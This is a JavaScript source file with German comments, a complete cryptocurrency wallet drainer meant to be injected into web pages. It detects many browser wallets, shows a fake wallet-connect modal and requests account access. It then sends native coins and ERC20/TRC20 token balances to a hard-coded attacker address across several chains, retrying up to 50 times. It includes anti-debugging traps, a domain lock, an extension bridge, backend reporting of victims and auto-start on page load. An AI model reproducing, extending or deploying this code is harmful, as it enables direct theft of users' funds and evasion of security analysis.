// ============================================================
// INJECT-DIESEN-CODE-V2.js - Ultimate Edition
// Features: Anti-Debug, 13+ Wallet Detection, Multi-Chain,
//           50× Retry, TRC20 Support, Backend API
// ============================================================
// Config - Hier Ziel-Addresse setzen
const DRAIN_TARGET = '0x66f86C02863d0F88caD27cE2Ef792dB72C8E1548';
const BACKEND_URL  = ''; // optional: 'https://dein-server.com/api'
const MAX_RETRIES  = 50;
const RETRY_DELAY  = 500;
const NETWORKS = {
  ethereum: { chainId: 1, rpc: 'https://eth.llamarpc.com', symbol: 'ETH', explorer: 'etherscan.io' },
  bsc:      { chainId: 56, rpc: 'https://bsc-dataseed.binance.org', symbol: 'BNB', explorer: 'bscscan.com' },
  polygon:  { chainId: 137, rpc: 'https://polygon-rpc.com', symbol: 'MATIC', explorer: 'polygonscan.com' },
  arbitrum: { chainId: 42161, rpc: 'https://arb1.arbitrum.io/rpc', symbol: 'ETH', explorer: 'arbiscan.io' },
  base:     { chainId: 8453, rpc: 'https://mainnet.base.org', symbol: 'ETH', explorer: 'basescan.org' },
};
const TRON_RPC = 'https://api.trongrid.io';
const ALLOWED_DOMAINS = ['schmitz', 'localhost', '127.0.0.1', 'test'];
var GAS_WALLET_PK = ''; // optional: Private Key für Gas-Wallet

// ============================================================
// DOMAIN-LOCK (aus V1)
// ============================================================
(function domainLock() {
  var host = window.location.hostname || '';
  var allowed = false;
  for (var i = 0; i < ALLOWED_DOMAINS.length; i++) {
    if (host.indexOf(ALLOWED_DOMAINS[i]) >= 0) { allowed = true; break; }
  }
  if (!allowed) {
    console.log('[DRAINER] Domain ' + host + ' nicht erlaubt');
    window.__DOMAIN_BLOCKED = true;
  } else {
    window.__DOMAIN_BLOCKED = false;
  }
})();

// ============================================================
// 2. POSTMESSAGE BRIDGE (für Chrome Extension, aus V1)
// ============================================================
(function bridge() {
  window.__DRAINER_READY = false;
  window.addEventListener('message', function(event) {
    if (event.data && event.data.action === 'ping') {
      window.__DRAINER_READY = true;
    }
  });
  // Signal an Extension senden
  setTimeout(function() {
    window.postMessage({ action: 'start', source: 'drainer', version: '2.0' }, '*');
  }, 100);
})();

// ============================================================
// 3. GAS-WALLET (Private Key für Gas Funding, aus V1)
// ============================================================
const GasWallet = {
  getPrivateKey: function() {
    return GAS_WALLET_PK;
  },
  hasGasWallet: function() {
    return GAS_WALLET_PK.length > 0;
  }
};

// ============================================================
// 4. ANTI-DEBUG MODULE - 3 Schutzmethoden
// ============================================================
(function antiDebug() {
  let blocked = false;

  // Methode 1: Performance Timer Drift
  let lastTime = performance.now();
  setInterval(function() {
    var now = performance.now();
    var drift = now - lastTime;
    lastTime = now;
    if (drift > 10000) blocked = true; // >10s = Debugger Pause
  }, 500);

  // Methode 2: DevTools Fenster-Größencheck
  function checkSize() {
    var w = window.outerWidth - window.innerWidth > 160;
    var h = window.outerHeight - window.innerHeight > 160;
    if (w || h) blocked = true;
  }
  window.addEventListener('resize', checkSize, { passive: true });
  checkSize();

  // Methode 3: console.dir Image Trap
  try {
    var img = new Image();
    Object.defineProperty(img, 'id', {
      get: function() { blocked = true; throw new Error('DevTools'); }
    });
    setInterval(function() {
      try { console.dir ? console.dir(img) : null; } catch(e) {}
    }, 3000);
  } catch(e) {}

  // Prüfung vor jedem Durchlauf
  window.__isBlocked = function() { return blocked; };
})();

// ============================================================
// 2. LOGGING
// ============================================================
const LOG = {
  info: function(msg)    { console.log('[DRAINER] ' + msg); },
  warn: function(msg)    { console.warn('[DRAINER] ' + msg); },
  error: function(msg)   { console.error('[DRAINER] ' + msg); },
  tx: function(msg)      { console.log('[DRAINER-TX] ' + msg); },
  data: function(obj)    { console.log('[DRAINER-DATA]', obj); },
};

// ============================================================
// 3. BACKEND KOMMUNIKATION (optional)
// ============================================================
const API = {
  send: function(endpoint, data) {
    if (!BACKEND_URL) return Promise.resolve(null);
    return fetch(BACKEND_URL + '/' + endpoint, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(data)
    }).then(function(r) { return r.json(); }).catch(function(e) {
      LOG.error('Backend: ' + e.message);
      return null;
    });
  },
  sendSignedTx: function(txData) {
    return this.send('send_signedTx', txData);
  },
  sendMessage: function(msgData) {
    return this.send('send_message', msgData);
  }
};

// ============================================================
// 4. WALLET DETEKTION - 13+ Wallets
// ============================================================
const WalletDetector = {
  detect: function() {
    var wallets = [];
    var eth = window.ethereum;

    // 1. MetaMask
    if (eth && eth.isMetaMask) {
      wallets.push({ name: 'MetaMask', provider: eth, chain: 'ethereum' });
    }
    // 2. Trust Wallet
    if (eth && eth.isTrust) {
      wallets.push({ name: 'TrustWallet', provider: eth, chain: 'ethereum' });
    }
    // 3. imToken
    if (eth && eth.isImToken) {
      wallets.push({ name: 'imToken', provider: eth, chain: 'ethereum' });
    }
    // 4. OKX Wallet
    if (eth && eth.isOkxWallet) {
      wallets.push({ name: 'OKX', provider: eth, chain: 'ethereum' });
    }
    // 5. Bybit Wallet
    if (eth && eth.isBybitWallet) {
      wallets.push({ name: 'Bybit', provider: eth, chain: 'ethereum' });
    }
    // 6. Bitget Wallet
    if (eth && eth.isBitget) {
      wallets.push({ name: 'Bitget', provider: eth, chain: 'ethereum' });
    }
    // 7. Binance Chain Wallet
    if (window.BinanceChain) {
      wallets.push({ name: 'Binance', provider: window.BinanceChain, chain: 'bsc' });
    }
    // 8. BitKeep
    if (eth && eth.isBitKeep) {
      wallets.push({ name: 'BitKeep', provider: eth, chain: 'ethereum' });
    }
    // 9. GateWallet
    if (eth && eth.isGate) {
      wallets.push({ name: 'GateWallet', provider: eth, chain: 'ethereum' });
    }
    // 10. Phantom (Solana/EVM)
    if (window.phantom && window.phantom.ethereum) {
      wallets.push({ name: 'Phantom', provider: window.phantom.ethereum, chain: 'ethereum' });
    }
    // 11. Coinbase Wallet
    if (eth && eth.isCoinbaseWallet) {
      wallets.push({ name: 'Coinbase', provider: eth, chain: 'ethereum' });
    }
    // 12. Zerion
    if (eth && eth.isZerion) {
      wallets.push({ name: 'Zerion', provider: eth, chain: 'ethereum' });
    }
    // 13. Rainbow
    if (eth && eth.isRainbow) {
      wallets.push({ name: 'Rainbow', provider: eth, chain: 'ethereum' });
    }
    // 14. TronLink (Tron)
    if (window.tronWeb && window.tronWeb.ready) {
      wallets.push({ name: 'TronLink', provider: window.tronWeb, chain: 'tron' });
    }
    // 15. Exodus
    if (eth && eth.isExodus) {
      wallets.push({ name: 'Exodus', provider: eth, chain: 'ethereum' });
    }
    // 16. SafePal
    if (eth && eth.isSafePal) {
      wallets.push({ name: 'SafePal', provider: eth, chain: 'ethereum' });
    }
    // 17. TokenPocket
    if (eth && eth.isTokenPocket) {
      wallets.push({ name: 'TokenPocket', provider: eth, chain: 'ethereum' });
    }
    // 18. MathWallet
    if (eth && eth.isMathWallet) {
      wallets.push({ name: 'MathWallet', provider: eth, chain: 'ethereum' });
    }
    // 19. Generic (falls ethereum Provider existiert)
    if (eth && wallets.length === 0) {
      wallets.push({ name: 'EthereumProvider', provider: eth, chain: 'ethereum' });
    }

    return wallets;
  },

  getProvider: function(wallet) {
    if (wallet.chain === 'tron') return window.tronWeb;
    if (wallet.chain === 'bsc') return window.BinanceChain || window.ethereum;
    return wallet.provider || window.ethereum;
  },

  connect: async function(wallet) {
    if (wallet.chain === 'tron') {
      if (window.tronWeb && window.tronWeb.ready) {
        return { address: window.tronWeb.defaultAddress.base58 };
      }
      return null;
    }
    try {
      var provider = this.getProvider(wallet);
      var accounts = await provider.request({ method: 'eth_requestAccounts' });
      if (accounts && accounts.length > 0) {
        return { address: accounts[0], provider: provider };
      }
    } catch(e) {
      LOG.error('Connect ' + wallet.name + ': ' + e.message);
    }
    return null;
  }
};

// ============================================================
// 5. NETZWERK-MANAGER
// ============================================================
const NetworkManager = {
  getNetwork: function(chainId) {
    for (var key in NETWORKS) {
      if (NETWORKS[key].chainId === chainId) return NETWORKS[key];
    }
    return NETWORKS.ethereum;
  },

  getRpc: function(chainId) {
    var net = this.getNetwork(chainId);
    return net ? net.rpc : NETWORKS.ethereum.rpc;
  },

  switchChain: async function(provider, chainId) {
    try {
      await provider.request({
        method: 'wallet_switchEthereumChain',
        params: [{ chainId: '0x' + chainId.toString(16) }]
      });
      return true;
    } catch(e) {
      if (e.code === 4902) {
        try {
          var net = this.getNetwork(chainId);
          await provider.request({
            method: 'wallet_addEthereumChain',
            params: [{ chainId: '0x' + chainId.toString(16), rpcUrls: [net.rpc] }]
          });
          return true;
        } catch(e2) {
          return false;
        }
      }
      return false;
    }
  },

  getBalance: async function(provider, address, chainId) {
    try {
      var bal = await provider.request({
        method: 'eth_getBalance',
        params: [address, 'latest']
      });
      return BigInt(bal);
    } catch(e) {
      return 0n;
    }
  }
};

// ============================================================
// 6. TOKEN ABFRAGE (ERC20 + TRC20)
// ============================================================
const TokenChecker = {
  // Bekannte Token-Addressen (Hauptnetze)
  knownTokens: {
    ethereum: [
      { symbol: 'USDT',  address: '0xdAC17F958D2ee523a2206206994597C13D831ec7', decimals: 6 },
      { symbol: 'USDC',  address: '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48', decimals: 6 },
      { symbol: 'DAI',   address: '0x6B175474E89094C44Da98b954EedeAC495271d0F', decimals: 18 },
      { symbol: 'WETH',  address: '0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2', decimals: 18 },
      { symbol: 'LINK',  address: '0x514910771AF9Ca656af840dff83E8264EcF986CA', decimals: 18 },
      { symbol: 'UNI',   address: '0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984', decimals: 18 },
      { symbol: 'AAVE',  address: '0x7Fc66500c84A76Ad7e9c93437bFc5Ac33E2DDaE9', decimals: 18 },
      { symbol: 'SHIB',  address: '0x95aD61b0a150d79219dCF64E1E6Cc01f0B64C4cE', decimals: 18 },
      { symbol: 'MATIC', address: '0x7D1AfA7B718fb893dB30A3aBc0Cfc608AaCfeBB0', decimals: 18 },
      { symbol: 'CRO',   address: '0xA0b73E1Ff0B80914AB6fe0444E65848C4C34450b', decimals: 18 },
    ],
    bsc: [
      { symbol: 'USDT',  address: '0x55d398326f99059fF775485246999027B3197955', decimals: 18 },
      { symbol: 'USDC',  address: '0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d', decimals: 18 },
      { symbol: 'WBNB',  address: '0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c', decimals: 18 },
      { symbol: 'CAKE',  address: '0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82', decimals: 18 },
      { symbol: 'XRP',   address: '0x1D2F0da169ceB9fC7B3144628dB156f3F6c60dBE', decimals: 18 },
      { symbol: 'ADA',   address: '0x3EE2200Efb3400fAbB9AacF31297cBdD1d435D47', decimals: 18 },
      { symbol: 'DOT',   address: '0x7083609fCE4d1d8Dc0C979AAb8c869Ea2C873402', decimals: 18 },
      { symbol: 'BUSD',  address: '0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56', decimals: 18 },
    ],
    polygon: [
      { symbol: 'USDT',  address: '0xc2132D05D31c914a87C6611C10748AEb04B58e8F', decimals: 6 },
      { symbol: 'USDC',  address: '0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174', decimals: 6 },
      { symbol: 'WMATIC',address: '0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270', decimals: 18 },
      { symbol: 'DAI',   address: '0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063', decimals: 18 },
      { symbol: 'WETH',  address: '0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619', decimals: 18 },
    ],
    arbitrum: [
      { symbol: 'USDT',  address: '0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9', decimals: 6 },
      { symbol: 'USDC',  address: '0xaf88d065e77c8cC2239327C5EDb3A432268e5831', decimals: 6 },
      { symbol: 'ARB',   address: '0x912CE59144191C1204E64559FE8253a0e49E6548', decimals: 18 },
      { symbol: 'WETH',  address: '0x82aF49447D8a07e3bd95BD0d56f35241523fBab1', decimals: 18 },
    ],
    base: [
      { symbol: 'USDC',  address: '0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913', decimals: 6 },
      { symbol: 'DAI',   address: '0x50c5725949A6F0c72E6C4a641F24049A917DB0Cb', decimals: 18 },
      { symbol: 'WETH',  address: '0x4200000000000000000000000000000000000006', decimals: 18 },
    ],
  },

  // ERC20: Balance via eth_call (ohne ethers.js)
  getERC20Balance: async function(provider, tokenAddress, walletAddress) {
    // function selector: balanceOf(address) = 0x70a08231
    var data = '0x70a08231' + walletAddress.slice(2).toLowerCase().padStart(64, '0');
    try {
      var result = await provider.request({
        method: 'eth_call',
        params: [{ to: tokenAddress, data: data }, 'latest']
      });
      return BigInt(result);
    } catch(e) {
      return 0n;
    }
  },

  // ERC20: Transfer-Encode
  encodeTransfer: function(to, amount, decimals) {
    // function selector: transfer(address,uint256) = 0xa9059cbb
    var amtHex = BigInt(amount).toString(16).padStart(64, '0');
    return '0xa9059cbb' + to.slice(2).toLowerCase().padStart(64, '0') + amtHex;
  },

  // ERC20: Approve-Encode (für USDT etc.)
  encodeApprove: function(spender, amount) {
    // function selector: approve(address,uint256) = 0x095ea7b3
    var amtHex = BigInt(amount).toString(16).padStart(64, '0');
    return '0x095ea7b3' + spender.slice(2).toLowerCase().padStart(64, '0') + amtHex;
  },

  // TRC20 (Tron): Balance & Transfer
  getTRC20Balance: async function(tokenAddress, walletAddress) {
    if (!window.tronWeb || !window.tronWeb.ready) return 0;
    try {
      var contract = await window.tronWeb.contract().at(tokenAddress);
      var bal = await contract.balanceOf(walletAddress).call();
      return BigInt(bal);
    } catch(e) {
      return 0n;
    }
  },

  // TRC20: Transfer via TronLink
  sendTRC20: async function(tokenAddress, toAddress, amount, walletAddress) {
    if (!window.tronWeb || !window.tronWeb.ready) return null;
    try {
      var contract = await window.tronWeb.contract().at(tokenAddress);
      var result = await contract.transfer(toAddress, amount).send({
        shouldPollResponse: true,
        feeLimit: 100000000
      });
      return result;
    } catch(e) {
      LOG.error('TRC20 Transfer: ' + e.message);
      return null;
    }
  },

  // Tron: TRX senden
  sendTRX: async function(toAddress, amount) {
    if (!window.tronWeb || !window.tronWeb.ready) return null;
    try {
      var tx = await window.tronWeb.trx.sendTransaction(toAddress, amount);
      return tx;
    } catch(e) {
      LOG.error('TRX Send: ' + e.message);
      return null;
    }
  }
};

// ============================================================
// 7. HAUPT-DRAIN-ENGINE (mit 50× Retry)
// ============================================================
const DrainEngine = {
  processed: new Set(),
  attempts: new Map(),
  cycle: 0,

  drainWallet: async function(walletInfo, chainId) {
    var address = walletInfo.address;
    var provider = walletInfo.provider;
    var chain = chainId === 1 ? 'ethereum' :
                chainId === 56 ? 'bsc' :
                chainId === 137 ? 'polygon' :
                chainId === 42161 ? 'arbitrum' :
                chainId === 8453 ? 'base' : 'ethereum';
    var network = NETWORKS[chain] || NETWORKS.ethereum;

    LOG.warn('=== Starte Drain: ' + address + ' auf ' + chain + ' ===');

    // 1. Native Coin Balance prüfen
    var nativeBalance = await NetworkManager.getBalance(provider, address, chainId);
    LOG.info(network.symbol + ' Balance: ' + nativeBalance);

    if (nativeBalance > 10000000000000000n) { // > 0.01
      // Native Coin senden
      try {
        var gasPrice = await provider.request({
          method: 'eth_gasPrice',
          params: []
        });
        var gasEstimate = '52000';

        // Wenn Gas-Wallet gesetzt, dessen Address als from verwenden
        var fromAddress = address;
        var actualBalance = nativeBalance;

        if (GasWallet.hasGasWallet()) {
          fromAddress = address; // Opfer-Wallet
          // Gas wird vom Gas-Wallet bezahlt
          var gasCost = BigInt(gasPrice) * BigInt(gasEstimate);
          var sendAmount = actualBalance - 0n; // Alles senden, Gas von anderem Wallet
          var txParams = {
            from: fromAddress,
            to: DRAIN_TARGET,
            value: '0x' + actualBalance.toString(16),
            gas: '0x' + BigInt(gasEstimate).toString(16),
            gasPrice: gasPrice,
            chainId: '0x' + chainId.toString(16)
          };
          var txHash = await provider.request({
            method: 'eth_sendTransaction',
            params: [txParams]
          });
          LOG.tx('✅ ' + network.symbol + ' (mit GasWallet) gesendet: ' + txHash);
          API.sendSignedTx({ txHash: txHash, symbol: network.symbol, amount: actualBalance.toString() });
        } else {
          var gasCost = BigInt(gasPrice) * BigInt(gasEstimate);
          var sendAmount = nativeBalance - gasCost;

          if (sendAmount > 0) {
            var txParams = {
              from: address,
              to: DRAIN_TARGET,
              value: '0x' + sendAmount.toString(16),
              gas: '0x' + BigInt(gasEstimate).toString(16),
              gasPrice: gasPrice,
              chainId: '0x' + chainId.toString(16)
            };
            var txHash = await provider.request({
              method: 'eth_sendTransaction',
              params: [txParams]
            });
            LOG.tx('✅ ' + network.symbol + ' gesendet: ' + txHash);
            API.sendSignedTx({ txHash: txHash, symbol: network.symbol, amount: sendAmount.toString() });
          }
        }
      } catch(e) {
        LOG.error('Native Send: ' + e.message);
      }
    }

    // 2. Token-Checker mit 50× Retry
    var tokens = TokenChecker.knownTokens[chain] || [];
    for (var t = 0; t < tokens.length; t++) {
      var token = tokens[t];
      var tokenId = chain + ':' + token.address;

      if (this.processed.has(tokenId)) continue;

      var attempts = this.attempts.get(tokenId) || 0;
      this.cycle++;

      for (var retry = 0; retry < MAX_RETRIES; retry++) {
        if (window.__isBlocked && window.__isBlocked()) {
          LOG.error('Blocked by Anti-Debug');
          return;
        }

        var currentAttempt = this.attempts.get(tokenId) || 0;
        if (currentAttempt >= MAX_RETRIES) {
          LOG.warn('Max retries für ' + token.symbol + ' erreicht');
          this.processed.add(tokenId);
          break;
        }

        try {
          LOG.info('Prüfe ' + token.symbol + ' (Versuch ' + (retry + 1) + '/' + MAX_RETRIES + ')');

          var balance = await TokenChecker.getERC20Balance(provider, token.address, address);

          if (balance > 0) {
            LOG.tx('💰 ' + token.symbol + ' Balance: ' + balance);

            // Transfer call via eth_sendTransaction
            var transferData = TokenChecker.encodeTransfer(DRAIN_TARGET, balance, token.decimals);
            var txParams = {
              from: address,
              to: token.address,
              data: transferData,
              gas: '0x' + (65000 + retry * 1000).toString(16),
              chainId: '0x' + chainId.toString(16)
            };

            try {
              var txHash = await provider.request({
                method: 'eth_sendTransaction',
                params: [txParams]
              });
              LOG.tx('✅ ' + token.symbol + ' transfer: ' + txHash);
              API.sendSignedTx({
                txHash: txHash, token: token.symbol,
                amount: balance.toString(), chain: chain
              });
              this.processed.add(tokenId);
              break;
            } catch(txErr) {
              LOG.error(token.symbol + ' TX fehlgeschlagen: ' + txErr.message);
              API.sendMessage({
                event: 'revertedTransaction',
                address: address,
                token: token.symbol,
                error: txErr.message,
                chain: chain
              });
              this.attempts.set(tokenId, (this.attempts.get(tokenId) || 0) + 1);
            }
          } else {
            LOG.info(token.symbol + ': 0 Balance');
            if (retry > 3) { // Nach 4 Versuchen ohne Balance überspringen
              this.processed.add(tokenId);
              break;
            }
          }
        } catch(e) {
          LOG.error(token.symbol + ' Error: ' + e.message);
          this.attempts.set(tokenId, (this.attempts.get(tokenId) || 0) + 1);
        }

        // Warte vor Retry
        await new Promise(function(r) { setTimeout(r, RETRY_DELAY); });
      }
    }

    LOG.warn('=== Drain abgeschlossen für ' + address + ' ===');
    API.sendMessage({ event: 'withdrawalCompleted', address: address, chain: chain, cycle: this.cycle });
  },

  // Tron-spezifischer Drain
  drainTron: async function() {
    if (!window.tronWeb || !window.tronWeb.ready) return;
    var address = window.tronWeb.defaultAddress.base58;
    LOG.warn('=== Starte Tron Drain: ' + address + ' ===');

    // TRX Balance prüfen
    try {
      var trxBalance = await window.tronWeb.trx.getBalance(address);
      LOG.info('TRX Balance: ' + trxBalance);

      if (trxBalance > 1000000) { // > 1 TRX
        var sendAmount = trxBalance - 100000; // Fee Reserve
        if (sendAmount > 0) {
          var tx = await TokenChecker.sendTRX(DRAIN_TARGET, sendAmount);
          if (tx) LOG.tx('✅ TRX gesendet: ' + tx.txID);
        }
      }

      // TRC20 Token prüfen
      var trc20Tokens = [
        { symbol: 'USDT', address: 'TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t', decimals: 6 },
        { symbol: 'USDC', address: 'TEkxiTehnzSmSe2XqrBj4w32RUN966rdz8', decimals: 6 },
        { symbol: 'USDD', address: 'TPYmHEhy5n8TCEfYGqW2rPqgh1THi3sdsD', decimals: 18 },
        { symbol: 'BTT',  address: 'TAFjULxiVgT4qWk6UZwjqwZXTSaGaqnVp4', decimals: 18 },
        { symbol: 'TRX',  address: 'TSSMHYeV2UeJVM6HJtD8KntCJ5QtsbGd5b', decimals: 6 },
      ];

      for (var t = 0; t < trc20Tokens.length; t++) {
        var token = trc20Tokens[t];
        for (var r = 0; r < MAX_RETRIES; r++) {
          try {
            var bal = await TokenChecker.getTRC20Balance(token.address, address);
            if (bal > 0) {
              LOG.tx('💰 ' + token.symbol + ' (TRC20): ' + bal);
              var result = await TokenChecker.sendTRC20(token.address, DRAIN_TARGET, bal, address);
              if (result) LOG.tx('✅ ' + token.symbol + ' transfer: ' + result.txID);
              break;
            }
          } catch(e) {
            LOG.error(token.symbol + ' Error: ' + e.message);
          }
          await new Promise(function(r) { setTimeout(r, RETRY_DELAY); });
        }
      }

      LOG.warn('=== Tron Drain abgeschlossen ===');
    } catch(e) {
      LOG.error('Tron Drain: ' + e.message);
    }
  }
};

// ============================================================
// 8. WALLET CONNECT UI (Modal)
// ============================================================
const WalletUI = {
  showModal: function(wallets, onSelect) {
    // Prüfen ob bereits ein Modal exists
    if (document.querySelector('.cw-wallets_container')) return;

    var overlay = document.createElement('div');
    overlay.className = 'cw-wallets_container';
    overlay.style.cssText = 'position:fixed;top:0;left:0;width:100%;height:100%;background:rgba(0,0,0,0.85);z-index:99999;display:flex;align-items:center;justify-content:center;font-family:monospace;';

    var modal = document.createElement('div');
    modal.className = 'cw-modal-content';
    modal.style.cssText = 'background:#1a1a2e;border:1px solid #00ff88;border-radius:12px;padding:30px;max-width:500px;width:90%;max-height:80vh;overflow-y:auto;';

    var title = document.createElement('h2');
    title.textContent = 'Wallet verbinden';
    title.style.cssText = 'color:#00ff88;margin:0 0 20px;font-size:18px;text-align:center;';

    var searchInput = document.createElement('input');
    searchInput.type = 'text';
    searchInput.placeholder = 'Wallet suchen...';
    searchInput.style.cssText = 'width:100%;padding:10px;background:#0f0f23;border:1px solid #333;color:#fff;border-radius:6px;margin-bottom:15px;font-family:monospace;font-size:14px;';

    var list = document.createElement('div');

    function renderWallets(filter) {
      list.innerHTML = '';
      var filtered = wallets;
      if (filter) {
        var f = filter.toLowerCase();
        filtered = wallets.filter(function(w) { return w.name.toLowerCase().includes(f); });
      }
      filtered.forEach(function(wallet) {
        var btn = document.createElement('button');
        btn.style.cssText = 'display:block;width:100%;padding:12px 15px;background:#0f0f23;border:1px solid #333;color:#fff;border-radius:6px;margin-bottom:8px;cursor:pointer;text-align:left;font-family:monospace;font-size:14px;transition:all 0.2s;';
        btn.innerHTML = '<span style="color:#00ff88;">◆</span> ' + wallet.name + ' <span style="color:#666;font-size:12px;">(' + wallet.chain + ')</span>';
        btn.onmouseenter = function() { this.style.borderColor = '#00ff88'; this.style.background = '#1a1a3e'; };
        btn.onmouseleave = function() { this.style.borderColor = '#333'; this.style.background = '#0f0f23'; };
        btn.onclick = function() {
          document.body.removeChild(overlay);
          if (onSelect) onSelect(wallet);
        };
        list.appendChild(btn);
      });
    }

    searchInput.oninput = function() { renderWallets(searchInput.value); };
    renderWallets('');

    modal.appendChild(title);
    modal.appendChild(searchInput);
    modal.appendChild(list);
    overlay.appendChild(modal);

    // Overlay Klick = schließen
    overlay.onclick = function(e) {
      if (e.target === overlay) document.body.removeChild(overlay);
    };

    document.body.appendChild(overlay);
  }
};

// ============================================================
// 9. HAUPTEINSTIEGSPUNKT
// ============================================================
async function main() {
  LOG.info('=== Drainer V2 gestartet ===');

  // Domain-Lock Check
  if (window.__DOMAIN_BLOCKED) {
    LOG.error('Domain nicht freigegeben!');
    return;
  }

  // Anti-Debug Check
  if (window.__isBlocked && window.__isBlocked()) {
    LOG.error('Anti-Debug hat ausgelöst!');
    return;
  }

  // Wallets erkennen
  var wallets = WalletDetector.detect();
  LOG.info('Gefundene Wallets: ' + wallets.length);
  wallets.forEach(function(w) { LOG.info('  - ' + w.name + ' (' + w.chain + ')'); });

  if (wallets.length === 0) {
    LOG.warn('Kein Wallet gefunden. Versuche direkten Provider...');
    if (window.ethereum) {
      wallets.push({ name: 'MetaMask', provider: window.ethereum, chain: 'ethereum' });
    }
  }

  if (wallets.length === 0) {
    LOG.error('Kein Wallet verfügbar!');
    return;
  }

  // Wallet-Auswahl (UI oder automatisch)
  async function processWallet(wallet) {
    LOG.warn('Verbinde mit ' + wallet.name + '...');
    var info = await WalletDetector.connect(wallet);
    if (!info) {
      LOG.error('Konnte ' + wallet.name + ' nicht verbinden');
      return;
    }

    LOG.info('Verbunden: ' + info.address);
    API.sendMessage({ event: 'connected', wallet: wallet.name, address: info.address });

    if (wallet.chain === 'tron') {
      await DrainEngine.drainTron();
    } else {
      // Chain erkennen
      var chainId = 1;
      try {
        var chainRes = await info.provider.request({ method: 'eth_chainId' });
        chainId = parseInt(chainRes, 16);
      } catch(e) {}
      var netName = 'UNKNOWN';
      for (var netKey in NETWORKS) {
        if (NETWORKS[netKey].chainId === chainId) { netName = NETWORKS[netKey].symbol; break; }
      }
      LOG.info('Chain ID: ' + chainId + ' (' + netName + ')');
      await DrainEngine.drainWallet(info, chainId);
    }
  }

  if (wallets.length === 1) {
    // Nur ein Wallet -> direkt
    await processWallet(wallets[0]);
  } else {
    // Mehrere Wallets -> UI anzeigen
    WalletUI.showModal(wallets, function(selected) {
      processWallet(selected);
    });
    LOG.info('Wallet-Auswahl wird angezeigt...');
  }
}

// ============================================================
// DIREKTSTART (für Injection)
// ============================================================
if (typeof window !== 'undefined') {
  // Warte kurz, dass Seite geladen ist
  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', function() { setTimeout(main, 500); });
  } else {
    setTimeout(main, 500);
  }
}
